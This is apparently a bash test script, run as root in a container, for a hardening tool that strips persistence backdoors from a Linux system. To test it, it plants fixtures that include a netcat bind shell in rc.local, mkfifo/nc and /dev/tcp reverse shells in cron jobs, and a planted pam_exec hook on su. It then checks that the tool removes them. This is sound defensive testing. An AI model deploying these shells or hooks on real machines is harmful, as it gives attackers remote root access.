#!/usr/bin/env bash
# 100-persistence.sh --apply: taking a line out leaves no loop that spins and no here-document whose text would run; "if [ -x P ]"
# around a program stays readable; lines already commented out are no errors on the next run; linked files are backed up with their
# text; a required service's drop-in, a job that needs an interactive shell, an application on 127.0.0.1, the good jobs of a
# run-parts folder and the optional programs of an edited packaged script stay. Runs as root in a container (systemctl is a stub).
if (( EUID != 0 )); then echo "persist-keep: needs root - tests/run-tests.sh runs it in a container"; exit 0; fi
REPO=$(cd "$(dirname "$0")/../.." && pwd)
pass=0 fail=0
eq() { if [[ $2 == "$3" ]]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL $1: want '$2' got '$3'"; fi; }
ex() { [[ -e $1 ]] && echo there || echo gone; }
act() { grep -vE '^[[:space:]]*(#|$)' "$1" 2>/dev/null; }
U=/etc/systemd/system; B=/usr/local/lib/qa/beacon; mkdir -p /usr/local/lib/qa /etc/cron.d /etc/cron.daily /etc/profile.d /opt/qajobs /opt/qabad /opt/qaapp /opt/qashared /etc/apt/apt.conf.d $U/qaapp@.service.d
printf '#!/bin/sh\nexit 0\n' >$B; chmod 755 $B
# loops
printf '#!/bin/sh\nwhile true; do\n  nc -lvp 4444 -e /bin/sh\ndone &\nexit 0\n' >/etc/rc.local; chmod 755 /etc/rc.local
printf 'while [ 1 ]; do\n  %s\n  echo x >>/tmp/qa-spin\ndone\nexport QA1=1\n' $B >/etc/profile.d/zz-qa-spin.sh
printf 'for ((;;)); do for i in a b; do\n  %s $i\n  done; done\nexport QA4=1\n' $B >/etc/profile.d/zz-qa-nest.bash; sed -i '1i #!/bin/bash' /etc/profile.d/zz-qa-nest.bash
printf '#!/bin/sh\nwhile true; do\n  /usr/bin/true site-check\n  %s\n  sleep 60\ndone\n' $B >/etc/cron.daily/qa-watch
printf 'for d in a b; do\n  %s $d\n  QA2="$QA2$d"\ndone\n' $B >/etc/profile.d/zz-qa-for.sh
printf '#!/bin/sh\n%s <<END\ntouch /tmp/qa-heredoc\nEND\n/usr/bin/true\n' $B >/etc/cron.daily/qa-here; chmod 755 /etc/cron.daily/qa-*
# start-up files, comments, links, a folder of an application in PATH
cp /etc/bash.bashrc /root/qa-bashrc; printf 'if [ -x %s ]; then\n  %s &\nfi\nexport QA3=1\n' $B $B >>/etc/bash.bashrc
printf '# nc -l 5555 shows the traffic\n' >>/root/.bashrc; printf 'PATH="/usr/local/bin:/opt/qaapp/.venv/bin:/usr/bin:/bin"\nPATH="/usr/local/bin:/opt/.x:/usr/bin:/bin"\n' >>/root/.profile
printf '%s &\nexport L=1\n' $B >/opt/qashared/p.sh; ln -s /opt/qashared/p.sh /etc/profile.d/zz-qa-link.sh
printf 'DPkg::Post-Invoke {"%s || true";};\nAPT::Qa "1";\n' $B >/opt/qashared/apt.conf; ln -s /opt/qashared/apt.conf /etc/apt/apt.conf.d/95qa
# cron
printf '0 2 * * * root /bin/bash -i -c "/usr/bin/true"\n0 3 * * * root mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.0.2.1 99 >/tmp/f\n' >/etc/cron.d/qa-i
printf '#!/bin/sh\n/usr/bin/true\n' >/opt/qajobs/backup; printf '#!/bin/bash\nbash -i >& /dev/tcp/192.0.2.9/443 0>&1\n' | tee /opt/qajobs/upd >/opt/qabad/upd; chmod 755 /opt/qajobs/* /opt/qabad/upd
printf '5 1 * * * root run-parts /opt/qajobs\n6 1 * * * root run-parts --report /opt/qabad\n' >/etc/cron.d/qa-jobs
# a required application: one of its programs may be written by others; a service with several instances
cp /bin/true /opt/qaapp/server; printf '#!/bin/sh\n' >/opt/qaapp/migrate; chmod 777 /opt/qaapp/migrate
printf '[Service]\nExecStart=/opt/qaapp/server %%i\n' >$U/qaapp@.service; printf '[Service]\nExecStartPre=/opt/qaapp/migrate\n' >$U/qaapp@.service.d/m.conf
# PAM: the program was the only thing that could refuse a wrong password
cp /etc/pam.d/su /root/qa-su; printf 'auth sufficient pam_rootok.so\nauth [success=1 default=ignore] pam_unix.so\nauth required pam_exec.so %s\nauth required pam_permit.so\n@include common-account\n@include common-session\n' $B >/etc/pam.d/su
for u in qakeep qaother; do id $u >/dev/null 2>&1 || useradd -m -s /bin/bash $u; done; echo 'qakeep:Qa-pass-1' | chpasswd
login() { local p; for p in Qa-pass-1 wrong; do su qaother -s /bin/bash -c "echo $p | su qakeep -c 'echo in-$p'" 2>/dev/null; done | paste -sd' '; }
# a packaged script that was edited and names a program that is not installed
f=/etc/cron.daily/dpkg; [[ -f $f ]] || printf '#!/bin/sh\nexit 0\n' >$f; grep -qx "$f" /var/lib/dpkg/info/base-files.list || echo $f >>/var/lib/dpkg/info/base-files.list
W=$(mktemp -d); mkdir -p "$W/stub" "$W/state"; printf 'if [ -x /usr/local/lib/qa/none ]; then\n  /usr/local/lib/qa/none\nfi\n' >>$f; dq=$(command -v dpkg-query)
printf '#!/bin/sh\ncase "$*" in *Conffiles*) echo "%s %s" ;; esac\nexec %s "$@"\n' $f 0123456789abcdef0123456789abcdef "$dq" >"$W/stub/dpkg-query"
# an application that listens on this machine only
P1=""; if command -v python3 >/dev/null && command -v ss >/dev/null; then mkdir -p /opt/qaback
  printf 'import http.server as h\nh.ThreadingHTTPServer(("127.0.0.1",18090),h.SimpleHTTPRequestHandler).serve_forever()\n' >/opt/qaback/app.py; python3 /opt/qaback/app.py >/dev/null 2>&1 & P1=$!; sleep 1; fi
cp -r "$REPO/." "$W/"; cp "$REPO/config.conf.example" "$W/config.conf"; printf 'FORENSICS_DONE="yes"\nTROJAN_FIX="no"\nREQUIRED_SERVICES=(ssh cron qaapp)\n' >>"$W/config.conf"
export CP_STATE_DIR="$W/state" CP_TS=qa; printf '#!/bin/sh\nexit 0\n' >"$W/stub/systemctl"; chmod +x "$W"/stub/*; export PATH="$W/stub:$PATH"
run() { (cd "$W" && CP_ASSUME_YES=1 bash ./100-persistence.sh "$1" >"$W/$2" 2>&1 </dev/null); }
state() { find /etc /usr/local /opt /root -type f -exec md5sum {} + 2>/dev/null | sort; }
state >"$W/s"; run --audit audit; eq "audit changes nothing" "" "$(state | diff "$W/s" -)"
run --apply out
eq "rc.local: the listener is off and the loop ends" "0 0" "$(act /etc/rc.local | grep -c 'nc -l') $(timeout 5 sh /etc/rc.local; wait; echo $?)"
eq "log-in files: no loop spins" "1 1" "$(timeout 5 bash -c '. /etc/profile.d/zz-qa-spin.sh; . /etc/profile.d/zz-qa-nest.bash; echo $QA1 $QA4')"
eq "a loop that waits by itself goes on" "1 1 0" "$(act /etc/cron.daily/qa-watch | grep -c 'sleep 60') $(act /etc/cron.daily/qa-watch | grep -c site-check) $(act /etc/cron.daily/qa-watch | grep -c break)"
eq "a loop over a list goes to its end" ab "$(bash -c '. /etc/profile.d/zz-qa-for.sh; echo $QA2')"
eq "a here-document goes with its command" "#!/bin/sh|/usr/bin/true|" "$(grep -v '^# disabled' /etc/cron.daily/qa-here | tr '\n' '|')"
eq "bash.bashrc: the program is off, the if around it parses" "0 1 0" "$(act /etc/bash.bashrc | grep -c "^  $B") $(act /etc/bash.bashrc | grep -c 'export QA3=1') $(bash -n /etc/bash.bashrc; echo $?)"
eq "PATH: an application's own folder stays, a hidden one goes" "1 0" "$(act /root/.profile | grep -c '/opt/qaapp/.venv') $(act /root/.profile | grep -c '/opt/\.x')"
eq "linked files: edited, and their text is in the backup" "0 0 1 1" "$(act /opt/qashared/p.sh | grep -c beacon) $(act /opt/qashared/apt.conf | grep -c beacon) $(grep -c "^$B" "$W/state/cp-backup/qa/opt/qashared/p.sh") $(grep -c '^DPkg' "$W/state/cp-backup/qa/opt/qashared/apt.conf")"
eq "cron: a job in an interactive shell stays, one wired to the network goes" "1 0" "$(act /etc/cron.d/qa-i | grep -c 'bash -i -c') $(act /etc/cron.d/qa-i | grep -c mkfifo)"
eq "run-parts folder with other jobs: only the backdoor goes" "there gone 1" "$(ex /opt/qajobs/backup) $(ex /opt/qajobs/upd) $(act /etc/cron.d/qa-jobs | grep -c '/opt/qajobs')"
eq "run-parts folder with nothing else: the line goes" 0 "$(act /etc/cron.d/qa-jobs | grep -c '/opt/qabad')"
eq "a required service's drop-in stays, also for its instances" there "$(ex $U/qaapp@.service.d/m.conf)"
eq "an optional program of an edited packaged script stays, the edit is reported" "1 1" "$(act $f | grep -c '^  /usr/local/lib/qa/none') $(grep -c "REPORT.*$f is no longer as its package" "$W/out")"
[[ -z $P1 ]] || eq "an application on 127.0.0.1 stays" "there alive 1" "$(ex /opt/qaback/app.py) $(kill -0 $P1 2>/dev/null && echo alive) $(grep -c "REPORT.*pid $P1) answers only this machine" "$W/out")"
eq "su takes the right password only, without the planted program" "in-Qa-pass-1 0" "$(login) $(act /etc/pam.d/su | grep -c pam_exec)"
eq "no errors" 0 "$(grep -c '\[ERROR\]' "$W/out")"
state >"$W/s"; run --apply out2; eq "second run changes nothing, without errors" " 0" "$(state | diff "$W/s" -) $(grep -cE '\[(ERROR|CHANGED)\]' "$W/out2")"
[[ -z $P1 ]] || kill $P1 2>/dev/null; cp /root/qa-bashrc /etc/bash.bashrc; cp /root/qa-su /etc/pam.d/su
(( fail )) && grep -hE 'CHANGED|ERROR|line [0-9]+:' "$W/out" "$W/out2" | cut -c1-240 | head -60
echo "persist-keep: $pass passed, $fail failed"; (( fail == 0 ))
